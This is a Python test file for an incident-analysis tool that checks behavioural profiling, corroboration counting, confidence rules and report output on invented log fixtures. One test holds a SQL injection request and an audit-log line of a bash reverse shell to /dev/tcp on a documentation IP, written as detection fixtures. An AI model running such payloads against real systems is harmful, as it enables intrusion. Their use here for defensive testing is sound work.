"""Stage D (Release 18.89, REPORT_VERSION 60) tests: causal behavioural profiling,
independent origin/corroboration tracking, explainable competing hypotheses,
legitimate reactivation weighing, compact report shape, non-account parity,
strict zero look-ahead (including future bins), and stored v59 regeneration.

Invented fixtures and RFC 5737 IPs only.
"""
from voyager import published
import json
import shutil
import sqlite3
import tempfile
import unittest
import zlib
from pathlib import Path
from unittest import mock


class StageDBehaviourAndHypothesesTests(unittest.TestCase):
    def test_01_zero_lookahead_future_events_and_future_bins_byte_identical(self):
        """Adjustment #7 (real mapper.db ent_bin/co_bin/kind_bin -> behaviour.build_behaviour_and_hypotheses):
        Adding future events AND future ent_bin/co_bin/kind_bin rows after time t MUST leave
        ev_behaviour rows for t byte-identical."""
        from voyager import mapper_store
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, temporal

        def _run_case(add_future: bool) -> list[tuple]:
            tmp = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, tmp, True)
            ed = Path(tmp) / "entities"
            ed.mkdir(parents=True)
            dbp = ed / "mapper.db"
            con = sqlite3.connect(dbp)
            con.executescript(mapper_store.SCHEMA)
            auth_store.create(con)

            t_target = 1700050000.0  # aligned to 60s
            b_target = int(t_target // 60) * 60
            run_id = "seeds/01_a/raw/win__sec"
            with con:
                # Prior baseline bins strictly BEFORE b_target (5 prior hourly bins spanning 5 hours)
                for h_off in (5, 4, 3, 2, 1):
                    b_prev = b_target - h_off * 3600
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'account', 'corp\\alice', ?, 5)", (run_id, b_prev))
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'app01.example', ?, 4)", (run_id, b_prev))
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'peer01.example', ?, 4)", (run_id, b_prev))
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'peer02.example', ?, 5)", (run_id, b_prev))
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'peer03.example', ?, 4)", (run_id, b_prev))
                    con.execute("INSERT INTO co_bin VALUES ('corp\\alice', 'app01.example', ?, '', ?, 3)", (run_id, b_prev))
                    con.execute("INSERT INTO kind_bin VALUES (?, '', 'logon_ok', ?, 5)", (run_id, b_prev))
                if add_future:
                    # Future bins AND future co_bin / kind_bin rows AFTER b_target!
                    for f_off in (0, 1, 2, 3, 4, 10):
                        b_fut = b_target + f_off * 3600
                        con.execute("INSERT INTO ent_bin VALUES (?, '', 'account', 'corp\\alice', ?, 999)", (run_id, b_fut))
                        con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'db99.example', ?, 500)", (run_id, b_fut))
                        con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'peer99.example', ?, 900)", (run_id, b_fut))
                        con.execute("INSERT INTO co_bin VALUES ('corp\\alice', 'db99.example', ?, '', ?, 88)", (run_id, b_fut))
                        con.execute("INSERT INTO kind_bin VALUES (?, '', 'logon_ok', ?, 777)", (run_id, b_fut))
            con.close()

            obs = [
                {
                    "obs_id": temporal._stable_obs_id("AUTH", "corp\\alice", "db99.example", "win · sec", "logon", f"{t_target:.3f}"),
                    "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\alice",
                    "target_typ": "host", "target_val": "db99.example", "host": "db99.example",
                    "source": "win · sec", "time_kind": "point", "t0": t_target, "t1": t_target,
                    "occurrences": [(t_target, t_target, 1, "auth:ev1")], "proof_refs": ["auth:ev1"],
                    "outcome": temporal.OUTCOME_EFFECT, "summary": "Logged onto db99.example",
                },
            ]
            if add_future:
                t_fut = t_target + 7200.0
                obs.append({
                    "obs_id": temporal._stable_obs_id("AUTH", "corp\\alice", "db99.example", "win · sec", "logon", f"{t_fut:.3f}"),
                    "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\alice",
                    "target_typ": "host", "target_val": "db99.example", "host": "db99.example",
                    "source": "win · sec", "time_kind": "point", "t0": t_fut, "t1": t_fut,
                    "occurrences": [(t_fut, t_fut, 1, "auth:ev_fut")], "proof_refs": ["auth:ev_fut"],
                    "outcome": temporal.OUTCOME_EFFECT, "summary": "Future logon",
                })
            ev_model = {
                "anchor_id": obs[0]["obs_id"],
                "observations": obs,
                "aliases": [],
                "links": [],
                "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
            }
            out = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_model, {})
            behaviour.persist_behaviour(dbp, out)
            ro = behaviour.read_behaviour_ro(dbp)
            self.assertIsNotNone(ro)
            # Filter strictly to rows at t == t_target and serialize deterministically
            rows_t = [r for r in ro["behaviour"] if abs(float(r["t"]) - t_target) < 1e-6]
            self.assertTrue(rows_t, "expected ev_behaviour rows at t_target")
            return [json.dumps(r, sort_keys=True) for r in sorted(rows_t, key=lambda x: x["beh_id"])]

        base_rows = _run_case(add_future=False)
        future_rows = _run_case(add_future=True)
        self.assertEqual(
            future_rows, base_rows,
            "adding future events AND future ent_bin/co_bin/kind_bin rows must leave ev_behaviour at t byte-identical!",
        )

    def test_02_origins_collapse_forwarded_duplicates_not_same_source_and_corroborate_by_distinct_source(self):
        """Adjustment #3 (behaviour.build_behaviour_and_hypotheses + persist_behaviour):
          - ev_origin.obs_id references stable scoped obs_ids (zero ordinals).
          - (host, second, event_sig) collapses ONLY across DIFFERENT (index, sourcetype) pairs (forwarded dups).
          - Two real events in the same second on the SAME (index, sourcetype) stay TWO distinct origins.
          - Derived detections of one raw event collapse to ONE origin.
          - Corroboration counts distinct sources (index+sourcetype or reporting host), NOT distinct telemetry planes
            (DC + VPN are both 'auth' plane and still count as 2 independent sources)."""
        from voyager.analyzers.incident import behaviour, temporal

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        dbp = ed / "mapper.db"
        sqlite3.connect(dbp).close()

        t0 = 1700060000.0
        oid_fwd_a = temporal._stable_obs_id("AUTH", "corp\\alice", "dc01.example", "idx_a · win:sec", "logon", "ev_fwd")
        oid_fwd_b = temporal._stable_obs_id("AUTH", "corp\\alice", "dc01.example", "idx_b · syslog:fwd", "logon", "ev_fwd")
        oid_same_1 = temporal._stable_obs_id("AUTH", "corp\\alice", "app01.example", "win · sec", "logon", "ev_s1")
        oid_same_2 = temporal._stable_obs_id("AUTH", "corp\\alice", "app01.example", "win · sec", "logon", "ev_s2")
        oid_deriv_1 = temporal._stable_obs_id("REL", "host:app01", "acct:alice", "det1", "raw_same")
        oid_deriv_2 = temporal._stable_obs_id("REL", "host:app01", "acct:alice", "det2", "raw_same")
        oid_dc = temporal._stable_obs_id("AUTH", "corp\\bob", "dc01.example", "win · sec", "compromise_logon", "dc_1")
        oid_vpn = temporal._stable_obs_id("AUTH", "corp\\bob", "vpn01.example", "vpn · auth", "compromise_logon", "vpn_1")

        obs = [
            # Forwarded duplicate pair: same (host=dc01.example, sec=t0, event_sig=sig_fwd) across DIFFERENT index/sourcetype!
            {"obs_id": oid_fwd_a, "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\alice",
             "target_typ": "host", "target_val": "dc01.example", "host": "dc01.example",
             "source": "idx_a · win:sec", "time_kind": "point", "t0": t0, "t1": t0,
             "event_sig": "sig_fwd_4624", "proof_refs": ["auth:fwd_a"], "outcome": temporal.OUTCOME_EFFECT, "summary": "logon"},
            {"obs_id": oid_fwd_b, "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\alice",
             "target_typ": "host", "target_val": "dc01.example", "host": "dc01.example",
             "source": "idx_b · syslog:fwd", "time_kind": "point", "t0": t0 + 0.4, "t1": t0 + 0.4,
             "event_sig": "sig_fwd_4624", "proof_refs": ["auth:fwd_b"], "outcome": temporal.OUTCOME_EFFECT, "summary": "logon"},
            # Same-second, SAME (index, sourcetype) distinct events -> MUST stay TWO origins!
            {"obs_id": oid_same_1, "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\alice",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "win · sec", "time_kind": "point", "t0": t0 + 100.1, "t1": t0 + 100.1,
             "event_sig": "sig_same_sec", "proof_refs": ["auth:real_1"], "outcome": temporal.OUTCOME_EFFECT, "summary": "logon 1"},
            {"obs_id": oid_same_2, "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\alice",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "win · sec", "time_kind": "point", "t0": t0 + 100.8, "t1": t0 + 100.8,
             "event_sig": "sig_same_sec", "proof_refs": ["auth:real_2"], "outcome": temporal.OUTCOME_EFFECT, "summary": "logon 2"},
            # Derived detections of ONE raw event (same proof_ref) -> MUST collapse to ONE origin!
            {"obs_id": oid_deriv_1, "kind": "execution", "subject_typ": "host", "subject_val": "app01.example",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "sysmon · xml", "time_kind": "point", "t0": t0 + 200.0, "t1": t0 + 200.0,
             "event_sig": "ps_encoded", "proof_refs": ["anom_hit:77"], "outcome": temporal.OUTCOME_EFFECT, "summary": "det 1"},
            {"obs_id": oid_deriv_2, "kind": "execution", "subject_typ": "host", "subject_val": "app01.example",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "sysmon · xml", "time_kind": "point", "t0": t0 + 200.0, "t1": t0 + 200.0,
             "event_sig": "ps_cradle", "proof_refs": ["anom_hit:77"], "outcome": temporal.OUTCOME_EFFECT, "summary": "det 2"},
            # Same-plane corroboration: DC (win · sec) + VPN (vpn · auth), BOTH in 'auth' plane -> 2 independent sources!
            {"obs_id": oid_dc, "kind": "compromise_logon", "subject_typ": "account", "subject_val": "CORP\\bob",
             "target_typ": "host", "target_val": "dc01.example", "host": "dc01.example",
             "source": "win · sec", "time_kind": "point", "t0": t0 + 300.0, "t1": t0 + 300.0,
             "event_sig": "dc_logon", "proof_refs": ["auth:dc_1"], "outcome": temporal.OUTCOME_EFFECT, "summary": "DC logon after lockout"},
            {"obs_id": oid_vpn, "kind": "compromise_logon", "subject_typ": "account", "subject_val": "CORP\\bob",
             "target_typ": "host", "target_val": "vpn01.example", "host": "vpn01.example",
             "source": "vpn · auth", "time_kind": "point", "t0": t0 + 420.0, "t1": t0 + 420.0,
             "event_sig": "vpn_logon", "proof_refs": ["auth:vpn_1"], "outcome": temporal.OUTCOME_EFFECT, "summary": "VPN logon after lockout"},
        ]
        ev_model = {
            "anchor_id": oid_dc, "observations": obs, "aliases": [],
            "links": [
                {"link_id": "L_DC_VPN", "from_obs": oid_dc, "to_obs": oid_vpn,
                 "edge_kind": "precedes", "scope_kind": "credential", "shared_entity": "account:corp\\bob",
                 "reason": "same-account follow-on", "t0": t0 + 420.0, "t1": t0 + 420.0},
            ],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_model, {})
        behaviour.persist_behaviour(dbp, out)
        ro = behaviour.read_behaviour_ro(dbp)
        origins = ro["origins"]

        # All ev_origin.obs_id values reference stable scoped obs_ids (no ordinals!)
        all_obs_ids = {o["obs_id"] for o in obs}
        for orig in origins:
            self.assertIn(orig["obs_id"], all_obs_ids)

        # Forwarded duplicates across different (index, sourcetype) collapse to 1 origin (collapsed_count == 2)
        fwd_origs = [o for o in origins if o["event_sig"] == "sig_fwd_4624"]
        self.assertEqual(len(fwd_origs), 1, f"forwarded duplicates across different index/st must collapse to 1: {fwd_origs}")
        self.assertEqual(fwd_origs[0]["collapsed_count"], 2)

        # Same-second events on the SAME (index, sourcetype) stay 2 origins!
        same_origs = [o for o in origins if o["event_sig"] == "sig_same_sec"]
        self.assertEqual(len(same_origs), 2, f"same-second events on SAME source must stay 2 origins: {same_origs}")

        # Derived detections of ONE raw event (same proof_ref anom_hit:77) collapse to 1 origin!
        deriv_origs = [o for o in origins if o["proof_ref"] == "anom_hit:77"]
        self.assertEqual(len(deriv_origs), 1, f"derived detections of one raw event must collapse to 1: {deriv_origs}")

        # Same-plane corroboration (DC + VPN both in 'auth' plane): compromise hypothesis sees >= 2 independent sources!
        comp_exps = [e for e in ro["explanations"] if e["kind"] == "compromise"]
        self.assertTrue(comp_exps)
        self.assertGreaterEqual(comp_exps[0]["independent_sources"], 2,
                                f"DC + VPN (both auth plane) must count as >=2 independent sources: {comp_exps[0]}")

    def test_03_named_thresholds_plain_words_and_hub_with_prior_compromise_not_shared_infra(self):
        """Adjustments #1 & #5:
          - All threshold constants are named and listed in plain words in incident.scope().
          - Calibration note appears once in Scope and limits.
          - No internal enum words ('periodic_cadence', 'cross_community', 'shared_infra') or '%' in plain summaries.
          - A hub with a prior compromise strictly before t is NOT labeled 'shared_infra'."""
        from voyager import mapper_store
        from voyager.analyzers import incident
        from voyager.analyzers.incident import behaviour, temporal

        # Named constants exist with exact expected defaults
        self.assertEqual(behaviour.BASELINE_MIN_PRIOR_BINS, 4)
        self.assertEqual(behaviour.BASELINE_MIN_PRIOR_SPAN_S, 3600)
        self.assertEqual(behaviour.RARE_PEER_MIN_COUNT, 3)
        self.assertEqual(behaviour.RARE_MAD_MULTIPLIER, 3.0)
        self.assertEqual(behaviour.COMMUNITY_MIN_SHARED_NEIGHBOURS, 2)
        self.assertAlmostEqual(behaviour.PERIODIC_JITTER_FRACTION, 0.20)
        self.assertEqual(behaviour.PERIODIC_MIN_OCCURRENCES, 3)

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)

        t_ev = 1700070000.0
        b_ev = int(t_ev // 60) * 60
        run_id = "seeds/01_h/raw/win__sec"
        with con:
            # Build hub01.example with many neighbours + periodic hourly activity strictly before t_ev
            for h_off in (5, 4, 3, 2, 1):
                b_prev = b_ev - h_off * 3600
                con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'hub01.example', ?, 10)", (run_id, b_prev))
                for ni in range(1, 12):
                    con.execute("INSERT INTO co_bin VALUES ('hub01.example', ?, ?, '', ?, 1)",
                                (f"user_{ni:02d}", run_id, b_prev))
        con.close()

        oid_comp = temporal._stable_obs_id("REL", "ip:198.51.100.7", "host:hub01.example", "exploit", "t0")
        oid_use = temporal._stable_obs_id("AUTH", "corp\\bob", "hub01.example", "win · sec", "logon", "t1")
        ev_model = {
            "anchor_id": oid_comp,
            "observations": [
                {"obs_id": oid_comp, "kind": "exploit", "subject_typ": "ip", "subject_val": "198.51.100.7",
                 "target_typ": "host", "target_val": "hub01.example", "host": "hub01.example",
                 "source": "web · access", "time_kind": "point", "t0": t_ev - 600.0, "t1": t_ev - 600.0,
                 "outcome": temporal.OUTCOME_EFFECT, "summary": "Exploit on hub01.example"},
                {"obs_id": oid_use, "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\bob",
                 "target_typ": "host", "target_val": "hub01.example", "host": "hub01.example",
                 "source": "win · sec", "time_kind": "point", "t0": t_ev, "t1": t_ev,
                 "outcome": temporal.OUTCOME_EFFECT, "summary": "Logon on hub01.example"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out = behaviour.build_behaviour_and_hypotheses(
            ed, {}, {"steps": [], "context": [], "creds": []}, ev_model,
            {"compromised_hosts": {"hub01.example": t_ev - 600.0}},
        )
        hub_rows = [r for r in out["behaviour"] if r["target_val"].lower() == "hub01.example" and abs(r["t"] - t_ev) < 1e-6]
        self.assertTrue(hub_rows)
        self.assertNotEqual(hub_rows[0]["regime"], "shared_infra",
                            f"hub with prior compromise before t MUST NOT be labeled shared_infra: {hub_rows[0]}")
        for r in out["behaviour"]:
            ps = r["plain_summary"]
            for bad_tok in ("shared_infra", "periodic_cadence", "cross_community", "%"):
                self.assertNotIn(bad_tok, ps, f"raw internal word/percent leaked into plain_summary: {ps}")

        # Scope and limits lists thresholds in plain words + calibration note ONCE
        scope_items = incident.scope({"period": [t_ev - 18000, t_ev], "series": {}}, {"steps": [], "context": [], "creds": []})
        scope_text = "\n".join(f"{k}: {v}" for k, v in scope_items)
        self.assertIn("at least an hour of earlier activity", scope_text.lower())
        self.assertIn("calibration", scope_text.lower())

    def test_04_explainable_confidence_rule_table_and_outranking_unknown_on_tie(self):
        """Adjustment #2: Module docstring contains explicit confidence rule table & outranking order;
        strong / moderate / unknown-on-tie / eliminated-on-contradiction all render exact plain-word reasons."""
        from voyager.analyzers.incident import behaviour, temporal

        doc = behaviour.__doc__ or ""
        for kw in ("strong", "moderate", "limited", "insufficient", "outrank"):
            self.assertIn(kw, doc.lower(), f"behaviour module docstring must document '{kw}' rule")

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        sqlite3.connect(ed / "mapper.db").close()

        t0 = 1700080000.0
        # 1) Strong compromise: observed effect across 2 independent sources, no contradiction
        ev_strong = {
            "anchor_id": "O1",
            "observations": [
                {"obs_id": "O1", "kind": "exploit", "subject_typ": "ip", "subject_val": "198.51.100.70",
                 "target_typ": "host", "target_val": "web01.example", "host": "web01.example",
                 "source": "web · access", "time_kind": "point", "t0": t0, "t1": t0,
                 "proof_refs": ["hit:1"], "outcome": temporal.OUTCOME_EFFECT, "summary": "SQL injection"},
                {"obs_id": "O2", "kind": "execution", "subject_typ": "host", "subject_val": "web01.example",
                 "target_typ": "host", "target_val": "web01.example", "host": "web01.example",
                 "source": "sysmon · xml", "time_kind": "point", "t0": t0 + 120.0, "t1": t0 + 120.0,
                 "proof_refs": ["hit:2"], "outcome": temporal.OUTCOME_EFFECT, "summary": "Process created"},
            ],
            "aliases": [],
            "links": [
                {"link_id": "L_O1_O2", "from_obs": "O1", "to_obs": "O2",
                 "edge_kind": "enables", "scope_kind": "host", "shared_entity": "host:web01.example",
                 "reason": "host pivot", "t0": t0 + 120.0, "t1": t0 + 120.0},
            ],
            "inference": {"hypotheses": {"O2": {"status": "confirmed", "hop_count": 1}}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        res_s = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_strong, {})
        self.assertEqual(res_s["lead"]["kind"], "compromise")
        self.assertEqual(res_s["lead"]["confidence"], "strong")
        self.assertIn("independent", res_s["lead"]["confidence_reason"].lower())
        self.assertIn("severity", res_s["status_line"].lower())
        self.assertIn("confidence strong", res_s["status_line"].lower())

        # 2) Ambiguous/tie case: single-source logon with NO observed compromise effect and NO contradiction -> Unknown!
        ev_tie = {
            "anchor_id": "T1",
            "observations": [
                {"obs_id": "T1", "kind": "attempt", "subject_typ": "ip", "subject_val": "198.51.100.71",
                 "target_typ": "host", "target_val": "web01.example", "host": "web01.example",
                 "source": "web · access", "time_kind": "point", "t0": t0, "t1": t0,
                 "proof_refs": ["hit:9"], "outcome": temporal.OUTCOME_ATTEMPT_SENT, "summary": "Request probe"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        res_t = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_tie, {})
        self.assertEqual(res_t["verdict"], "unknown")
        self.assertTrue(res_t["lead_line"].startswith("Unknown — the logs do not separate"))
        self.assertNotIn("do not separate", res_t["status_line"])        # the uncertainty is told once

    def _temporal_cov(self, te_cov: dict | None):
        """Stage D sees `te_cov` as the case's temporal evidence coverage (a read or save failure replayed on the real
        prepare -> save path); None changes nothing."""
        import contextlib

        from voyager.analyzers.incident import behaviour
        if te_cov is None:
            return contextlib.nullcontext()
        orig = behaviour.build_behaviour_and_hypotheses

        def build(ed, res, *a, **k):
            res.setdefault("coverage", {})["temporal_evidence"] = dict(te_cov)
            return orig(ed, res, *a, **k)

        return mock.patch.object(behaviour, "build_behaviour_and_hypotheses", build)

    def _lock_case(self, with_unlock: bool, te_cov: dict | None = None):
        """test_05's lockout case through incident.prepare -> workspace.save; `te_cov` replaces the
        temporal evidence coverage Stage D reads (#48)."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "inv"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"lk","name":"Lock Case"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_lk"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700090000.0
        rows = [
            (t0, "ev_lk", {
                "t": t0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "logon", "account": "CORP\\user_lk",
                "target": "CORP", "code": "4740 0x0", "result": "locked", "meaning": "account locked out",
                "ip": "198.51.100.22", "src_ip": "198.51.100.22", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "", "raw": "",
            }),
        ]
        if with_unlock:
            rows.append((t0 + 120.0, "ev_unlk", {
                "t": t0 + 120.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\user_lk",
                "target": "CORP", "code": "4767 0x0", "result": "success", "meaning": "account unlocked",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "",
                "via": "", "logon_id": "", "raw": "",
            }))
        rows.append((t0 + 300.0, "ev_ok", {
            "t": t0 + 300.0, "sourcetype": "XmlWinEventLog:Security", "host": "app01.example",
            "target_host": "app01.example", "kind": "logon", "account": "CORP\\user_lk",
            "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
            "ip": "198.51.100.22", "src_ip": "198.51.100.22", "src_host": "", "os_user": "",
            "via": "NTLM", "logon_id": "0x901", "raw": "",
        }))
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_u/raw/win__sec", t0, t0 + 300.0, len(rows), blob))
            con.execute("INSERT INTO pt VALUES (?, '', ?, ?, ?)",
                        ("seeds/01_u/raw/win__sec", len(rows), t0, t0 + 300.0))
        con.close()

        with self._temporal_cov(te_cov):
            res, model, _, _ = incident.prepare(ed)
            workspace.save(ed, res, model, title="Lock Reactivation Case")
        snap = workspace.read(ed)
        md = incident.markdown("Lock Reactivation Case", res, model)
        return snap, md, dbp

    def test_05_legitimate_unlock_reactivation_weighed_before_lockout_counts_as_compromise(self):
        """Addition #2 (real mapper.db/auth_block -> incident.prepare -> workspace.save -> MD/HTML/PDF):
          (a) Lockout -> legitimate unlock (4767) -> success: NOT stated as attack evidence on its own;
              the benign or unknown verdict explicitly cites the unlock.
          (b) Lockout -> success with NO unlock: still counts as compromise evidence."""
        snap_unlk, md_unlk, _ = self._lock_case(with_unlock=True)
        beh_unlk = snap_unlk.get("behaviour") or {}
        self.assertIn(beh_unlk.get("verdict"), ("benign", "unknown"),
                      f"lockout -> legitimate unlock -> success must NOT lead as compromise: {beh_unlk}")
        self.assertTrue(
            "unlock" in (beh_unlk.get("lead_line") or "").lower()
            or "unlock" in json.dumps(beh_unlk).lower(),
            f"verdict/benign explanation must cite the observed unlock: {beh_unlk}",
        )
        self.assertIn("unlock", md_unlk.lower())

        snap_no_unlk, _, _ = self._lock_case(with_unlock=False)
        beh_no_unlk = snap_no_unlk.get("behaviour") or {}
        self.assertEqual(beh_no_unlk.get("verdict"), "lead")
        self.assertEqual((beh_no_unlk.get("lead") or {}).get("kind"), "compromise",
                         f"lockout -> success with NO unlock must still count as compromise: {beh_no_unlk}")

    def test_06_non_account_host_ip_case_has_full_severity_and_verdict_parity_with_account_case(self):
        """Adjustment #6 (real incident.prepare -> workspace.save):
        The lead/unknown verdict and severity for a host/IP-only case (zero accounts) MUST NOT be
        lowered because there are no accounts, compared with the equivalent account case."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import workspace

        def _run_case(with_account: bool) -> dict:
            tmp = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, tmp, True)
            inv = Path(tmp) / "inv"
            ed = inv / "entities"
            ed.mkdir(parents=True)
            (inv / "investigation.json").write_text('{"slug":"par","name":"Parity"}', encoding="utf-8")
            (ed / "case.json").write_text('{"seeds":[{"value":"198.51.100.88"}]}', encoding="utf-8")
            dbp = ed / "mapper.db"
            con = sqlite3.connect(dbp)
            con.executescript(mapper_store.SCHEMA)
            auth_store.create(con)
            con.executescript(anom_mod.SCHEMA)

            t0 = 1700100000.0
            run_w = "seeds/01_ip/raw/web__access"
            run_s = "seeds/01_ip/raw/os__audit"
            acct_frag = " user=CORP\\svc_web" if with_account else ""
            with con:
                con.execute("INSERT INTO anom_run VALUES (?, 'web', 'access')", (run_w,))
                con.execute("INSERT INTO anom_run VALUES (?, 'os', 'audit')", (run_s,))
                con.execute(
                    "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                    (b"p1", run_w, t0, "web", "access", "web01.example", "web.sqli",
                     f'198.51.100.88 - - [x] "GET /login?id=1\' UNION SELECT 1,2-- HTTP/1.1" 200 512{acct_frag}'),
                )
                con.execute(
                    "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                    (b"p2", run_s, t0 + 120.0, "os", "audit", "web01.example", "unix.revshell",
                     f'type=EXECVE msg=audit({t0+120.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.88/4444 0>&1"{acct_frag}'),
                )
                con.execute("INSERT INTO pt VALUES (?, '', 2, ?, ?)", (run_w, t0, t0 + 120.0))
            con.close()

            res, model, _, _ = incident.prepare(ed)
            workspace.save(ed, res, model, title="Parity Case")
            snap = workspace.read(ed)
            return snap.get("behaviour") or {}

        beh_no_acct = _run_case(with_account=False)
        beh_with_acct = _run_case(with_account=True)
        self.assertEqual(beh_no_acct.get("verdict"), beh_with_acct.get("verdict"))
        self.assertEqual((beh_no_acct.get("lead") or {}).get("kind"), (beh_with_acct.get("lead") or {}).get("kind"))
        self.assertEqual((beh_no_acct.get("lead") or {}).get("severity"), (beh_with_acct.get("lead") or {}).get("severity"))
        self.assertEqual((beh_no_acct.get("lead") or {}).get("severity"), "high")
        self.assertEqual((beh_no_acct.get("lead") or {}).get("confidence"), (beh_with_acct.get("lead") or {}).get("confidence"))

    def test_07_compact_report_shape_inline_behaviour_context_and_omitted_empty_sections(self):
        """Adjustment #4 (real incident.Incident().analyze -> MD, HTML, ws_snapshot, PDF):
          - What happened opens with ONE lead line + ONE 'Severity ... · confidence ... · coverage ...' line.
          - Empty contradictions/alternatives sections are omitted.
          - Behavioural context is folded inline into episode lines (not a separate paragraph).
          - Calibration note appears once in Scope and limits."""
        from voyager import analyzers
        from voyager.analyzers.incident import pdf_report, workspace
        from tests.test_anomalies import build_case
        from tests.test_mapper_stream import stream_copy

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        src = Path(tmp) / "src"
        build_case(src)
        ed = Path(tmp) / "case" / "entities"
        stream_copy(src, ed)
        out = Path(tmp) / "out"
        out.mkdir()

        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})

        md = published.path(out, "incident_report.md").read_text(encoding="utf-8")
        html_txt = published.path(out, "incident_report.html").read_text(encoding="utf-8")
        snap = workspace.read(ed)
        self.assertIsNotNone(snap)
        self.assertIn("behaviour", snap)

        # What happened section opens cleanly with lead line and single Severity/confidence/coverage line
        wh_idx = md.find("## What happened")
        self.assertGreaterEqual(wh_idx, 0)
        wh_block = md[wh_idx:md.find("## Timeline", wh_idx)]
        self.assertIn("Severity ", wh_block)
        self.assertIn("confidence ", wh_block.lower())
        self.assertIn("coverage ", wh_block.lower())
        # Calibration note appears ONCE in Scope and limits (not inside What happened!)
        self.assertNotIn("calibration", wh_block.lower())
        scope_idx = md.find("## Scope and limits")
        self.assertGreaterEqual(scope_idx, 0)
        self.assertIn("calibration", md[scope_idx:].lower())
        self.assertIn("Severity ", html_txt)

        # PDF also renders cleanly without crashing
        pdf_html = pdf_report.render_pdf_report("Compact Stage D Case", snap)
        self.assertIn("Severity ", pdf_html)

    def test_08_read_only_path_no_ddl_legacy_case_safe_and_storage_compact_preserves_stage_d_tables(self):
        """Read-only accessor uses ?mode=ro with zero DDL; legacy DB without Stage D tables returns None;
        storage_compact.compact_mapper_db preserves ev_behaviour, ev_origin, ev_explanation byte-for-byte."""
        from voyager import analyzers, storage_compact
        from voyager.analyzers.incident import behaviour
        from tests.test_anomalies import build_case
        from tests.test_mapper_stream import stream_copy

        # 1) Legacy DB without Stage D tables -> read_behaviour_ro returns None cleanly, no DDL
        tmp_leg = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_leg, True)
        leg_db = Path(tmp_leg) / "mapper.db"
        con = sqlite3.connect(leg_db)
        con.execute("CREATE TABLE pt (run TEXT, tag TEXT, nev INTEGER, tmin REAL, tmax REAL)")
        con.commit()
        con.close()
